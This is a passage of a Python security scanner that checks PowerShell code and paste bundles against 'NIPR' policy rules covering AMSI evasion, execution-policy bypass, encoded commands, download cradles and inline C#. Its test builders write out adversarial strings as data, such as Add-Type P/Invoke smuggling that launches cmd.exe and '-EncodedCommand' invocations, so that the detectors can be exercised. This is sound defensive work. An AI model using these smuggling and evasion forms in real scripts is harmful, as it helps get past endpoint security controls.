        msgs.append("-WindowStyle Hidden with -Command forbidden")
    if RE_HIDDEN_STYLE.search(statement) and not txt_rev:
        if not _is_allowed_hidden_file_launcher(statement, has_reviewer, has_cmd, suffix):
            msgs.append("-WindowStyle Hidden requires explicit PowerShell -File launcher and SECURITY-REVIEWER comment")
    if RE_NONPUBLIC.search(statement):
        msgs.append("BindingFlags NonPublic reflection forbidden")
    if RE_INLINE_CS.search(statement) or RE_INLINE_CS_SPLAT.search(statement) or RE_DLLIMPORT.search(statement):
        msgs.append("Add-Type -MemberDefinition/-TypeDefinition / DllImport forbidden")
    if RE_ROGUE_RUNSPACE.search(statement) and not is_anax_helper:
        msgs.append("rogue runspace (RunspaceFactory/CreateRunspace/[powershell]::Create) forbidden outside Invoke-AnaxRunspace helper")
    if RE_ASSEMBLY_LOAD.search(statement):
        msgs.append("Assembly::Load forbidden")
    if RE_SPLIT_BASE64.search(statement):
        msgs.append("split/concatenated base64 in FromBase64String forbidden")
    if RE_BYPASS_LITERAL.search(statement):
        msgs.append("literal 'Bypass' token string forbidden")
    return msgs


def _check_amsi(
    rel_path: str,
    lines: list[str],
    here_lines: set[int],
    here_closers: dict[int, int] | None = None,
) -> list[str]:
    """Check PowerShell source or paste bundle for AMSI trigger patterns.

    Args:
        rel_path: relative path to the file being scanned.
        lines: full list of lines in the file.
        here_lines: line indices strictly inside here-string bodies.
        here_closers: optional map of here-string closing line index to post-delimiter offset.

    Returns:
        List of NIPR-AMSI finding strings (empty for an exempt path).
    """
    if not _amsi_in_scope(rel_path):
        return []
    findings: list[str] = []
    closers = here_closers or {}
    suffix = pathlib.PurePosixPath(rel_path).suffix.lower()
    helper_lines = _anax_runspace_lines(rel_path, lines, suffix, here_lines, closers)
    joined = _joined_lines(lines, closers)
    for idx, line in enumerate(lines):
        if is_comment_line(line, suffix, in_herestring=(idx in here_lines)):
            continue
        in_helper = idx in helper_lines
        has_rev = has_reviewer_comment_above(lines, idx, suffix=suffix)
        skip = closers.get(idx, 0)
        statement = joined[idx]
        for stmt in {line, statement} - {None}:
            code = _code_part(stmt, skip_prefix=skip)
            for msg in _amsi_statement_findings(code, rel_path, in_helper, has_rev, suffix):
                finding = f"{rel_path}:{idx + 1}: NIPR-AMSI {msg}"
                if finding not in findings:
                    findings.append(finding)
    code_body = "\n".join(
        "" if is_comment_line(ln, suffix, in_herestring=(i in here_lines)) else _code_part(ln, skip_prefix=closers.get(i, 0))
        for i, ln in enumerate(lines)
    )
    for m in RE_SPLIT_BASE64_ML.finditer(code_body):
        lineno = code_body[:m.start()].count("\n") + 1
        finding = f"{rel_path}:{lineno}: NIPR-AMSI split/concatenated base64 in FromBase64String forbidden"
        if finding not in findings:
            findings.append(finding)
    findings.extend(_check_amsi_herestrings(rel_path, lines))
    return findings


def _check_amsi_herestrings(rel_path: str, lines: list[str]) -> list[str]:
    """Flag here-strings whose body contains PowerShell code payloads.

    Args:
        rel_path: relative path to the file being scanned.
        lines: full list of lines in the file.

    Returns:
        List of NIPR-AMSI finding strings (empty when no executable here-strings found).
    """
    if not _amsi_in_scope(rel_path):
        return []
    findings: list[str] = []
    reported_starts: set[int] = set()
    pairs, _ = _iter_herestring_lines(lines)
    for idx, here_start in pairs:
        if here_start not in reported_starts and RE_PS_CODE_PAYLOAD.search(lines[idx]):
            findings.append(
                f"{rel_path}:{here_start + 1}: NIPR-AMSI PowerShell code payload inside here-string forbidden"
            )
            reported_starts.add(here_start)
    return findings


def is_comment_line(line: str, suffix: str, in_herestring: bool = False) -> bool:
    """Return True when a line outside a here-string is purely a comment.

    Args:
        line: single source line to inspect.
        suffix: lower-case file extension.
        in_herestring: True when the line lies inside a PowerShell here-string body.

    Returns:
        True if the line is blank or a pure comment outside a here-string.
    """
    if in_herestring:
        return False
    stripped = line.lstrip()
    if not stripped:
        return True
    if suffix in {".ps1", ".psm1", ".psd1", ".py", ".sh", ".yml", ".yaml", ".txt"}:
        return stripped.startswith("#")
    return False


def has_reviewer_comment_above(lines: list[str], idx: int, window: int = 8, suffix: str = "") -> bool:
    """Return True if a security-reviewer comment block appears within window lines above idx.

    Args:
        lines: list of source lines in the file.
        idx: zero-based line index of the target statement.
        window: maximum number of preceding comment lines to check.
        suffix: lower-case file extension (embedded single-quoted comments allowed only in .txt pastes).

    Returns:
        True if an authorized reviewer comment block was found, False otherwise.
    """
    start = max(0, idx - window)
    comment_lines = []
    for i in range(idx - 1, start - 1, -1):
        stripped = lines[i].strip()
        if not stripped:
            continue
        if stripped.startswith("#"):
            comment_lines.append(stripped)
        elif stripped.startswith("<#") and not re.search(r"#>\s*\S", stripped):
            comment_lines.append(stripped)
        elif suffix == ".txt" and RE_TXT_QUOTED_COMMENT.fullmatch(stripped):
            comment_lines.append(stripped[1:].lstrip())
        else:
            break
    if not comment_lines:
        return False
    block = " ".join(reversed(comment_lines))
    return bool(RE_REVIEWER_COMMENT.search(block))


def _is_test_file(rel_path: str) -> bool:
    """Return True if rel_path is under the top-level tests/ folder, the only place for negative fixtures.

    A file named like a test (test_*, *_test.py, *.tests.ps1) elsewhere, for example under scripts/gov/, is scanned:
    a name alone must not exempt a file that can reach a gov device.
    """
    return rel_path.replace("\\", "/").startswith("tests/")


def _code_part(line: str, skip_prefix: int = 0) -> str:
    """Return line without a trailing PowerShell '#' comment (a '#' outside quotes/subexpressions).

    Honors backtick escapes (`"), doubled quotes ("" / ''), $(...) nesting, and here-string closers.

    Args:
        line: one source line.
        skip_prefix: leading closing-delimiter length (e.g., '@) to blank before lexing.

    Returns:
        The text before the comment, or the whole line when it has none.
    """
    stack: list[str] = []
    pos, n = min(max(skip_prefix, 0), len(line)), len(line)
    prefix = " " * pos
    while pos < n:
        if not stack or stack[-1] in {"sub", "par"}:
            ch = line[pos]
            if ch == "#" and (pos == skip_prefix or line[pos - 1].isspace() or line[pos - 1] == ";"):
                return prefix + line[skip_prefix:pos]
        pos = _step_ps_char(line, pos, stack)
    return prefix + line[skip_prefix:] if skip_prefix > 0 else line


def _joined_lines(lines: list[str], here_closers: dict[int, int] | None = None) -> list[str | None]:
    """Return, for each line, the statement it starts with its backtick-continued lines joined (PowerShell).

    A backtick continues a line only when it ends the code part: a backtick at the end of a comment does not,
    because a PowerShell comment ends at the end of its line.

    Args:
        lines: list of source lines in the file.
        here_closers: optional map of here-string closing line index to post-delimiter offset.

    Returns:
        A list as long as lines: item i is line i plus each next line while its code part ends with a backtick;
        None for a line that continues the line above. scan_text scans each raw line as well, so no line is skipped.
    """
    closers = here_closers or {}
    out: list[str | None] = []
    i = 0
    while i < len(lines):
        text, j = lines[i], i
        while j + 1 < len(lines):
            code = _code_part(text, skip_prefix=closers.get(j, 0) if j == i else 0).rstrip()
            if not code.endswith("`") or not code.strip():
                break
            j += 1
            text = code[:-1] + " " + lines[j].strip()
        out.append(text)
        out.extend([None] * (j - i))
        i = j + 1
    return out


_PS_BASE64_RULES: tuple[tuple[re.Pattern[str], str], ...] = (
    (RE_BASE64_KIND, "NIPR-5 Kind = 'base64' paste embed forbidden (use Kind = 'text' and plain-text files)"),
    (RE_BASE64_ZIP_BLOB, "NIPR-5 base64-encoded ZIP/binary blob (UEsDB...) forbidden"),
    (RE_BASE64_DATA_URI, f"NIPR-5 embedded literal base64 data URI (>{BASE64_MAX_LITERAL_LEN} chars) forbidden"),
    (RE_FROMBASE64_LITERAL, f"NIPR-5 literal base64 payload (>{BASE64_MAX_LITERAL_LEN} chars) in FromBase64String forbidden"),
)


def _check_ps_invariants(
    rel_path: str, suffix: str, idx: int, line: str, lines: list[str], skip_prefix: int = 0
) -> list[str]:
    """Check PowerShell-specific NIPR invariants (2, 3, 5, 6, 7) on one line.

    Args:
        rel_path: relative path to the file being scanned.
        suffix: lower-case extension of the file.
        idx: zero-based line index.
        line: text of the line.
        lines: full list of lines in the file.
        skip_prefix: leading closing-delimiter length (e.g., '@) to blank before lexing.

    Returns:
        List of violation finding strings.
    """
    findings: list[str] = []
    lineno = idx + 1
    if suffix in {".ps1", ".psm1", ".txt"} and RE_INLINE_CS_SPLAT.search(line):
        findings.append(f"{rel_path}:{lineno}: NIPR-2 inline C# compilation (Add-Type splatted TypeDefinition/MemberDefinition) forbidden")
    if RE_INLINE_CS.search(line):
        findings.append(f"{rel_path}:{lineno}: NIPR-2 inline C# compilation (Add-Type/csc.exe) forbidden")
    if RE_TEMP_PS1.search(line):
        findings.append(f"{rel_path}:{lineno}: NIPR-3 .ps1 execution/staging in %TEMP% forbidden")
    if RE_IEX.search(line) or RE_SB_CREATE.search(line):
        findings.append(f"{rel_path}:{lineno}: NIPR-5 Invoke-Expression / [ScriptBlock]::Create / InvokeScript forbidden")
    if RE_TLS_DOWNGRADE.search(line):
        findings.append(f"{rel_path}:{lineno}: NIPR-5 TLS 1.0/1.1 downgrade (-bor 3072 / Ssl3 / Tls / Tls11 / 48 / 192 / 768) forbidden")
    for pat, msg in _PS_BASE64_RULES:
        if pat.search(line):
            findings.append(f"{rel_path}:{lineno}: {msg}")
    if suffix in {".ps1", ".psm1", ".txt"} and RE_HIDDEN_OR_LNK.search(line) and not _is_txt_reviewer_line(line, suffix):
        if not has_reviewer_comment_above(lines, idx, suffix=suffix):
            findings.append(
                f"{rel_path}:{lineno}: NIPR-6 -WindowStyle Hidden or WScript.Shell .lnk "
                "requires a security-reviewer comment block directly above ('# SECURITY-REVIEWER: <reason>')"
            )
    if RE_WEBCLIENT.search(line):
        findings.append(f"{rel_path}:{lineno}: NIPR-7 unbounded WebClient forbidden (use bounded HttpWebRequest/TimeoutSec)")
    if RE_DEFAULT_CREDS_TRUE.search(line):
        findings.append(f"{rel_path}:{lineno}: NIPR-7 UseDefaultCredentials = $true forbidden on external targets")
    if RE_DOWNLOAD_CRADLE.search(line):
        findings.append(f"{rel_path}:{lineno}: NIPR-5 download cradle (DownloadString/DownloadData) forbidden")
    findings.extend(_check_recon(rel_path, lineno, line, skip_prefix=skip_prefix))
    findings.extend(_check_rule_set(rel_path, lineno, line, "NIPR-ELEV", ELEV_RULES, skip_prefix=skip_prefix))
    findings.extend(_check_rule_set(rel_path, lineno, line, "NIPR-TAMPER", TAMPER_RULES, skip_prefix=skip_prefix))
    return findings


def _check_rule_set(
    rel_path: str, lineno: int, line: str, code: str, rules: tuple[tuple[str, re.Pattern[str]], ...], skip_prefix: int = 0
) -> list[str]:
    """Check the code part of one statement (comments and strings blanked) against a named rule set.

    Args:
        rel_path: relative path to the file being scanned.
        lineno: 1-based line number of the statement.
        line: raw or backtick-joined statement text.
        code: finding code to report, for example NIPR-ELEV.
        rules: (kind, pattern) pairs.
        skip_prefix: leading closing-delimiter length (e.g., '@) to blank before lexing.

    Returns:
        List of finding strings (empty when clean).
    """
    text = _code_part(line, skip_prefix=skip_prefix)
    hits: list[str] = []
    for kind, pattern in rules:
        for match in pattern.finditer(text):
            hits.append(f"{rel_path}:{lineno}: {code} {kind} forbidden ({match.group(0)})")
    return hits



def _check_recon(rel_path: str, lineno: int, line: str, skip_prefix: int = 0) -> list[str]:
    """Check one PowerShell or paste statement for network-reconnaissance patterns (NIPR-RECON).

    Args:
        rel_path: relative path to the file being scanned.
        lineno: 1-based line number of the statement.
        line: raw or backtick-joined statement text.
        skip_prefix: leading closing-delimiter length (e.g., '@) to blank before lexing.

    Returns:
        List of NIPR-RECON finding strings (empty when clean).
    """
    code = _code_part(line, skip_prefix=skip_prefix)
    hits: list[str] = []
    for kind, pattern in RECON_RULES:
        for match in pattern.finditer(code):
            if kind == "raw socket" and RE_LOOPBACK_LISTENER.search(code):
                continue
            hits.append(f"{rel_path}:{lineno}: NIPR-RECON {kind} forbidden ({match.group(0)})")
    return hits


def _check_base64_blocks(rel_path: str, suffix: str, lines: list[str], here_lines: set[int]) -> list[str]:
    """Check for multi-line base64 binary blocks and >256-char literals decoded via FromBase64String.

    Args:
        rel_path: relative path to the file being scanned.
        suffix: lower-case extension of the file.
        lines: full list of lines in the file.
        here_lines: line indices strictly inside here-string bodies.

    Returns:
        List of NIPR-5 violation finding strings.
    """
    findings: list[str] = []
    run_start: int | None = None
    run_lines = 0
    run_chars = 0
    has_from_b64 = False

    def _flush_run() -> None:
        """Record a NIPR-5 finding when the active multi-line base64 run exceeds the limit."""
        if run_start is not None and run_lines >= 2 and run_chars > BASE64_MAX_LITERAL_LEN:
            findings.append(
                f"{rel_path}:{run_start + 1}: NIPR-5 multi-line base64 binary data block "
                f"({run_chars} chars > {BASE64_MAX_LITERAL_LEN}) forbidden"
            )

    for idx, line in enumerate(lines):
        if is_comment_line(line, suffix, in_herestring=(idx in here_lines)):
            _flush_run()
            run_start, run_lines, run_chars = None, 0, 0
            continue
        if RE_FROMBASE64_CALL.search(line):
            has_from_b64 = True
        stripped = line.strip()
        if RE_BASE64_BLOCK_LINE.match(stripped):
            if run_start is None:
                run_start = idx
            run_lines += 1
            run_chars += len(stripped)
        else:
            _flush_run()
            run_start, run_lines, run_chars = None, 0, 0
    _flush_run()

    if has_from_b64:
        for idx, line in enumerate(lines):
            if is_comment_line(line, suffix, in_herestring=(idx in here_lines)):
                continue
            if RE_BASE64_DATA_URI.search(line) or RE_FROMBASE64_LITERAL.search(line):
                continue
            if RE_BASE64_LONG_LITERAL.search(line):
                findings.append(
                    f"{rel_path}:{idx + 1}: NIPR-5 literal base64 payload "
                    f"(>{BASE64_MAX_LITERAL_LEN} chars) in file using FromBase64String forbidden"
                )
    return findings


def _scan_herestring_end(text: str, pos: int, quote: str) -> int:
    """Advance pos past a PowerShell here-string body opened by @' or @\" until line-start '@ or \"@.

    Args:
        text: full PowerShell source text.
        pos: index immediately after the opener newline.
        quote: opening quote character ("'" or '"').

    Returns:
        Index immediately after the closing delimiter, or len(text) if unclosed.
    """
    closer = quote + "@"
    n = len(text)
    while pos < n:
        nl = text.find("\n", pos)
        if text[pos:pos + 2] == closer:
            return pos + 2
        if nl == -1:
            return n
        pos = nl + 1
    return n


def _scan_quoted_end(text: str, pos: int, quote: str) -> int:
    """Advance pos past a PowerShell single- or double-quoted string literal.

    Args:
        text: full PowerShell source text.
        pos: index of the opening quote character.
        quote: opening quote character ("'" or '"').

    Returns:
        Index immediately after the closing quote, or len(text) if unclosed.
    """
    n = len(text)
    i = pos + 1
    while i < n:
        ch = text[i]
        if quote == '"' and ch == "`" and i + 1 < n:
            i += 2
            continue
        if ch == quote:
            if i + 1 < n and text[i + 1] == quote:
                i += 2
                continue
            return i + 1
        i += 1
    return n


def _strip_ps_block_comments(text: str) -> str:
    """Strip PowerShell <# ... #> block comments outside quoted strings, here-strings, and # comments.

    Preserves exact line numbers by replacing each stripped block comment with its newline count (or a space
    for a single-line block comment).

    Args:
        text: raw PowerShell source text.

    Returns:
        Text with only real PowerShell <# ... #> block comments blanked out.
    """
    out: list[str] = []
    i, n = 0, len(text)
    while i < n:
        ch = text[i]
        if ch == "@" and i + 1 < n and text[i + 1] in {"'", '"'}:
            q = text[i + 1]
            j = i + 2
            while j < n and text[j] in {" ", "\t", "\r"}:
                j += 1
            if j < n and text[j] == "\n":
                end = _scan_herestring_end(text, j + 1, q)
                out.append(text[i:end])
                i = end
                continue
        if ch in {"'", '"'}:
            end = _scan_quoted_end(text, i, ch)
            out.append(text[i:end])
            i = end
            continue
        if ch == "#" and (i == 0 or text[i - 1] in {" ", "\t", "\r", "\n", ";"}):
            nl = text.find("\n", i)
            end = n if nl == -1 else nl + 1
            out.append(text[i:end])
            i = end
            continue
        if ch == "<" and i + 1 < n and text[i + 1] == "#":
            close = text.find("#>", i + 2)
            end = n if close == -1 else close + 2
            newlines = text[i:end].count("\n")
            out.append("\n" * newlines if newlines else " ")
            i = end
            continue
        out.append(ch)
        i += 1
    return "".join(out)


def _prepare_fips_lines(text: str, suffix: str) -> list[str]:
    """Strip real <# ... #> block comments while keeping .txt embedded runs isolated from outer lines.

    Args:
        text: raw file text.
        suffix: lower-case file extension.

    Returns:
        List of lines with real PowerShell block comments stripped and original 1:1 line numbering preserved.
    """
    if suffix != ".txt":
        return _strip_ps_block_comments(text).splitlines()
    raw_lines = text.splitlines()
    result = [""] * len(raw_lines)
    i, n = 0, len(raw_lines)
    while i < n:
        is_emb = bool(RE_TXT_EMBEDDED_LINE.fullmatch(raw_lines[i].strip()))
        start, chunk = i, []
        while i < n:
            m = RE_TXT_EMBEDDED_LINE.fullmatch(raw_lines[i].strip())
            if bool(m) != is_emb:
                break
            chunk.append(m.group(1).replace("''", "'") if m else raw_lines[i])
            i += 1
        cleaned = _strip_ps_block_comments("\n".join(chunk)).splitlines()
        cleaned.extend([""] * (len(chunk) - len(cleaned)))
        result[start:i] = cleaned[: i - start]
    return result


def _check_fips(
    rel_path: str,
    text: str,
    here_lines: set[int],
    here_closers: dict[int, int],
) -> list[str]:
    """Flag explicit FIPS-unsafe .NET *Managed crypto classes in PowerShell sources and pastes outside tests/.

    Args:
        rel_path: relative path to the file being scanned.
        text: raw file text.
        here_lines: line indices strictly inside PowerShell here-string bodies.
        here_closers: map of here-string closing line index to post-delimiter offset.

    Returns:
        List of NIPR-FIPS finding strings (empty when clean or exempt).
    """
    if not _amsi_in_scope(rel_path):
        return []
    suffix = pathlib.PurePosixPath(rel_path).suffix.lower()
    stripped_lines = _prepare_fips_lines(text, suffix)
    findings: list[str] = []
    for idx, line in enumerate(stripped_lines):
        in_here = idx in here_lines
        if is_comment_line(line, suffix, in_herestring=in_here):
            continue
        code = _code_part(line, skip_prefix=0 if suffix == ".txt" else here_closers.get(idx, 0))
        for match in RE_FIPS_MANAGED.finditer(code):
            finding = (
                f"{rel_path}:{idx + 1}: NIPR-FIPS FIPS-unsafe class forbidden "
                f"({match.group(0)}; use ::Create() or *CryptoServiceProvider)"
            )
            if finding not in findings:
                findings.append(finding)
    return findings


def _extend_unique(target: list[str], items: list[str]) -> None:
    """Append each item not already in target, preserving order.

    Args:
        target: finding list to extend in place.
        items: new findings to append.
    """
    for item in items:
        if item not in target:
            target.append(item)


def scan_text(rel_path: str, text: str) -> list[str]:
    """Scan a file's text against all 7 DEC-NIPR invariants and return findings.

    Args:
        rel_path: relative path to the file being scanned.
        text: contents of the file as string.

    Returns:
        List of violation finding strings.
    """
    findings: list[str] = []
    suffix = pathlib.PurePosixPath(rel_path).suffix.lower()
    lines = text.splitlines()
    is_test = _is_test_file(rel_path)
    ps_like = suffix in {".ps1", ".psm1", ".psd1", ".txt"}
    if ps_like:
        here_pairs, here_closers = _iter_herestring_lines(lines)
        here_lines = {i for i, _ in here_pairs}
        joined = _joined_lines(lines, here_closers)
    else:
        here_lines = set()
        here_closers = {}
        joined = list(lines)

    for idx, line in enumerate(lines):
        # Scan the raw line and, when it starts a backtick-continued statement, the joined statement too:
        # a line is never skipped because of the line above it.
        in_here = idx in here_lines
        skip = here_closers.get(idx, 0)
        texts = [] if is_comment_line(line, suffix, in_herestring=in_here) else [line]
        statement = joined[idx]
        if statement is not None and statement != line and not is_comment_line(statement, suffix, in_herestring=in_here):
            texts.append(statement)
        for stmt in texts:
            _extend_unique(findings, _scan_statement(rel_path, suffix, idx, stmt, lines, is_test, skip_prefix=skip))
    _extend_unique(findings, _check_amsi(rel_path, lines, here_lines, here_closers))
    _extend_unique(findings, _check_fips(rel_path, text, here_lines, here_closers))
    if not is_test and ps_like:
        _extend_unique(findings, _check_base64_blocks(rel_path, suffix, lines, here_lines))
        for idx, line in enumerate(lines):
            if RE_REQUIRES_ADMIN.search(line):
                findings.append(f"{rel_path}:{idx + 1}: NIPR-ELEV #Requires -RunAsAdministrator forbidden")
    return findings


def _scan_statement(
    rel_path: str,
    suffix: str,
    idx: int,
    statement: str,
    lines: list[str],
    is_test: bool,
    skip_prefix: int = 0,
) -> list[str]:
    """Check one statement (a raw line or a joined backtick-continued statement) against the invariants.

    Args:
        rel_path: relative path to the file being scanned.
        suffix: lower-case extension of the file.
        idx: zero-based index of the line the statement starts on.
        statement: text to check.
        lines: full list of lines in the file.
        is_test: True for a fixture under tests/ (only invariant 1 applies).
        skip_prefix: leading closing-delimiter length (e.g., '@) to blank before lexing.

    Returns:
        List of violation finding strings.
    """
    findings: list[str] = []
    lineno = idx + 1
    # Invariant 1 applies everywhere (including tests & CI workflows)
    if RE_EXEC_BYPASS.search(statement):
        findings.append(f"{rel_path}:{lineno}: NIPR-1 -ExecutionPolicy Bypass/Unrestricted forbidden")
    if is_test:
        return findings
    if RE_SET_EXECPOLICY.search(statement):
        findings.append(f"{rel_path}:{lineno}: NIPR-1 Set-ExecutionPolicy forbidden (any value, any scope)")
    if RE_ENCODED_CMD.search(statement):
        findings.append(f"{rel_path}:{lineno}: NIPR-5 -EncodedCommand forbidden")
    if suffix in {".ps1", ".psm1", ".txt"} and RE_UNBLOCK.search(statement):
        findings.append(f"{rel_path}:{lineno}: NIPR-1 Unblock-File / Zone.Identifier removal forbidden")
    # Invariant 4: hardcoded OneDrive / tenant paths
    if RE_HARDCODED_ONEDRIVE.search(statement):
        findings.append(f"{rel_path}:{lineno}: NIPR-4 hardcoded 'OneDrive - United States Air Force' path forbidden")
    for match in RE_HARDCODED_SITE.finditer(statement):
        slug = match.group(1).lower()
        if slug not in PLACEHOLDER_SITE_SLUGS:
            findings.append(f"{rel_path}:{lineno}: NIPR-4 hardcoded tenant site URL forbidden ({match.group(0)})")
    if suffix in {".ps1", ".psm1", ".psd1", ".txt"}:
        findings.extend(_check_ps_invariants(rel_path, suffix, idx, statement, lines, skip_prefix=skip_prefix))
    return findings


def tracked_files(root: pathlib.Path) -> list[pathlib.Path]:
    """Return git-tracked files under root, falling back to rglob when not a git repo.

    Args:
        root: repository root Path.

    Returns:
        List of Path objects for tracked files.
    """
    res = subprocess.run(
        ["git", "-C", str(root), "ls-files", "-z"],
        capture_output=True,
        text=True,
        check=False,
    )
    if res.returncode == 0 and res.stdout:
        paths = []
        for entry in res.stdout.split("\0"):
            if entry:
                p = root / entry
                if p.is_file():
                    paths.append(p)
        return paths
    return [p for p in root.rglob("*") if p.is_file()]


def should_scan(rel_path: str) -> bool:
    """Return True if rel_path should be scanned by nipr_guard."""
    norm = rel_path.replace("\\", "/")
    if norm == SELF_REL:
        return False
    if any(norm.startswith(prefix) for prefix in SKIP_PREFIXES):
        return False
    return pathlib.PurePosixPath(norm).suffix.lower() in SCAN_SUFFIXES


def scan_repo(root: pathlib.Path, paths: list[str] | None = None) -> list[str]:
    """Scan all eligible files under root (or explicit paths) and return findings.

    Args:
        root: repository root directory Path.
        paths: optional list of string file paths to scan explicitly.

    Returns:
        List of violation finding strings across all scanned targets.
    """
    findings: list[str] = []
    if paths:
        targets = [pathlib.Path(p).resolve() for p in paths]
    else:
        targets = tracked_files(root)
    for path in targets:
        if not path.is_file():
            continue
        try:
            rel = path.resolve().relative_to(root.resolve()).as_posix()
        except ValueError:
            rel = path.name
        if not paths and not should_scan(rel):
            continue
        try:
            text = path.read_text(encoding="utf-8", errors="ignore")
        except OSError:
            continue
        findings.extend(scan_text(rel, text))
    return findings


def _pinvoke_test_cases() -> list[tuple[str, str, str, str]]:
    """Build NIPR-2 P/Invoke unit test cases: the old Anax window DPI/AUMID forms are caught everywhere (no allowlist).

    Returns:
        List of (label, relative_path, content, expected_code) tuples.
    """
    dpi_ok = (
        "Add-Type -Namespace Anax -Name Dpi -MemberDefinition "
        "'[DllImport(\"user32.dll\")] public static extern IntPtr SetThreadDpiAwarenessContext(IntPtr c);' -ErrorAction Stop"
    )
    rade_try_ok = (
        "try { Add-Type -Namespace Rade -Name Dpi -MemberDefinition "
        "'[DllImport(\"user32.dll\")] public static extern bool SetProcessDPIAware();' } catch {}"
    )
    aumid_ok = (
        "Add-Type -Namespace Anax -Name Aumid -MemberDefinition "
        "'[DllImport(\"shell32.dll\",CharSet=CharSet.Unicode)] public static extern int "
        "SetCurrentProcessExplicitAppUserModelID(string id);'"
    )
    mismatched_dll = (
        "Add-Type -Namespace Anax -Name Dpi -MemberDefinition "
        "'[DllImport(\"shell32.dll\")] public static extern bool SetProcessDPIAware();'"
    )
    sneaky = (
        "Add-Type -Namespace Anax -Name Dpi -MemberDefinition "
        "'[DllImport(\"kernel32.dll\")] public static extern IntPtr GetCurrentProcess();'"
    )
    return [
        ("NIPR-2 catches DPI P/Invoke in engine/ (allowlist removed)", "engine/anax_ui.ps1", dpi_ok, "NIPR-2"),
        ("NIPR-2 catches DPI P/Invoke in built .txt paste (allowlist removed)", "paste/anax.txt", dpi_ok, "NIPR-2"),
        ("NIPR-2 catches legacy Rade.Dpi after G6 cutover", "engine/anax_ui.ps1", rade_try_ok, "NIPR-2"),
        ("NIPR-2 catches AUMID P/Invoke in engine/ (allowlist removed)", "engine/anax_ui.ps1", aumid_ok, "NIPR-2"),
        ("NIPR-2 catches AUMID P/Invoke in built .txt paste (allowlist removed)", "paste/anax.txt", aumid_ok, "NIPR-2"),
        ("NIPR-2 catches DPI P/Invoke outside engine/", "src/app/WebBridge.ps1", dpi_ok, "NIPR-2"),
        ("NIPR-2 catches mismatched DLL/API pair in Anax.Dpi", "engine/ui.ps1", mismatched_dll, "NIPR-2"),
        ("NIPR-2 catches non-DPI DllImport in Anax.Dpi", "engine/ui.ps1", sneaky, "NIPR-2"),
    ] + _pinvoke_smuggling_cases(dpi_ok)


def _pinvoke_smuggling_cases(dpi_ok: str) -> list[tuple[str, str, str, str]]:
    """Build adversarial NIPR-2 P/Invoke smuggling regression test cases.

    Args:
        dpi_ok: valid single-line Anax.Dpi statement used as a smuggling prefix.

    Returns:
        List of (label, relative_path, content, expected_code) tuples.
    """
    non_extern = (
        "Add-Type -Namespace Anax -Name Dpi -MemberDefinition "
        "'[DllImport(\"user32.dll\")] public static extern bool SetProcessDPIAware(); "
        "public static void Pwn() { System.Diagnostics.Process.Start(\"cmd.exe\"); }'"
    )
    entrypoint = (
        "Add-Type -Namespace Anax -Name Aumid -MemberDefinition "
        "'[DllImport(\"shell32.dll\", EntryPoint=\"ShellExecuteW\")] "
        "public static extern IntPtr SetCurrentProcessExplicitAppUserModelID(IntPtr h);'"
    )
    verbatim_dll = (
        "Add-Type -Namespace Anax -Name Dpi -MemberDefinition "
        "'[DllImport(\"user32.dll\")] public static extern bool SetProcessDPIAware(); "
        "[DllImport(@\"kernel32.dll\")] public static extern System.IntPtr LoadLibrary(string n);'"
    )
    concat_evil = "Add-Type -Namespace Anax -Name Dpi -MemberDefinition ($evil + '[DllImport(\"user32.dll\")] public static extern bool SetProcessDPIAware();')"
    semi_smuggle = dpi_ok + "; Add-Type -Type" + "Def $evil"
    catch_smuggle = "try { " + dpi_ok + " } catch { Add-Type -Type" + "Def $evil }"
    txt_splat = dpi_ok + "; $p = @{ Type" + "Definition = $evil }; Add-Type @p"
    return [
        ("NIPR-2 catches non-extern C# method in Anax.Dpi", "engine/ui.ps1", non_extern, "NIPR-2"),
        ("NIPR-2 catches EntryPoint redirect in Anax.Aumid", "engine/ui.ps1", entrypoint, "NIPR-2"),
        ("NIPR-2 catches verbatim @kernel32.dll smuggling", "engine/ui.ps1", verbatim_dll, "NIPR-2"),
        ("NIPR-2 catches dynamic string concat in Anax.Dpi", "engine/ui.ps1", concat_evil, "NIPR-2"),
        ("NIPR-2 catches semicolon-smuggled Add-Type -TypeDef", "engine/ui.ps1", semi_smuggle, "NIPR-2"),
        ("NIPR-2 catches catch-block smuggled Add-Type -TypeDef", "engine/ui.ps1", catch_smuggle, "NIPR-2"),
        ("NIPR-2 catches splatted TypeDefinition in .txt paste", "paste/anax.txt", txt_splat, "NIPR-2"),
    ]


def _encoded_code_test_cases() -> list[tuple[str, str, str, str]]:
    """Build NIPR-5 encoded-command and base64 PowerShell paste-embed test cases.

    Args:
        None.

    Returns:
        List of (label, relative_path, content, expected_code) tuples.
    """
    enc_full = "powershell.exe -Encoded" + "Command JABhAD0AMQA="
    enc_encod = "powershell.exe -Enc" + "od JABhAD0AMQA="
    enc_enco = "pwsh -En" + "co JABhAD0AMQA="
    enc_short = "powershell.exe -E" + "nc JABhAD0AMQA="
    enc_ec = "pwsh -E" + "C JABhAD0AMQA="
    enc_e = "powershell.exe -NoProfile -" + "e JABhAD0AMQAwADAAMAAwAA=="
    b64_kind = "Kind = 'ba" + "se64'"
    psm1_b64 = "$files += @{ Dir = 'src'; Name = 'Foo.psm1'; " + b64_kind + "; Sha = '0123456789ab' }"
    ps1_b64 = "$files += @{ " + b64_kind + "; Dir = 'src'; Name = 'Run.ps1'; Sha = '0123456789ab' }"
    zip_b64 = "$files += @{ Dir = 'flow'; Name = '90161Z-T24-full-flows-r6.zip'; " + b64_kind + " }"
    psm1_txt = "$files += @{ Dir = 'src'; Name = 'Foo.psm1'; Kind = 'text'; Sha = '0123456789ab' }"
    area52_ok = "$url = 'https://org.area52.example/sites/example'"   # invented host (AGENTS.md "Data boundary": example in code)
    return [
        ("NIPR-5 catches -EncodedCommand in ps1", "engine/run.ps1", enc_full, "NIPR-5"),
        ("NIPR-5 catches -Encod prefix in ps1", "engine/run.ps1", enc_encod, "NIPR-5"),
        ("NIPR-5 catches -Enco prefix in ps1", "engine/run.ps1", enc_enco, "NIPR-5"),
        ("NIPR-5 catches -Enc alias in txt paste", "dist/paste.txt", enc_short, "NIPR-5"),
        ("NIPR-5 catches -EC alias in workflow", ".github/workflows/ci.yml", enc_ec, "NIPR-5"),
        ("NIPR-5 catches powershell -e <base64>", "engine/run.ps1", enc_e, "NIPR-5"),
        ("NIPR-5 allows -Encoding UTF8", "engine/run.ps1", "Get-Content $p -Encoding UTF8", ""),
        ("NIPR-5 allows grep -e in shell", "scripts/check.sh", "grep -e foo -e bar file.txt", ""),
        ("NIPR-5 catches Kind='base64' on .psm1 in txt paste", "dist/paste.txt", psm1_b64, "NIPR-5"),
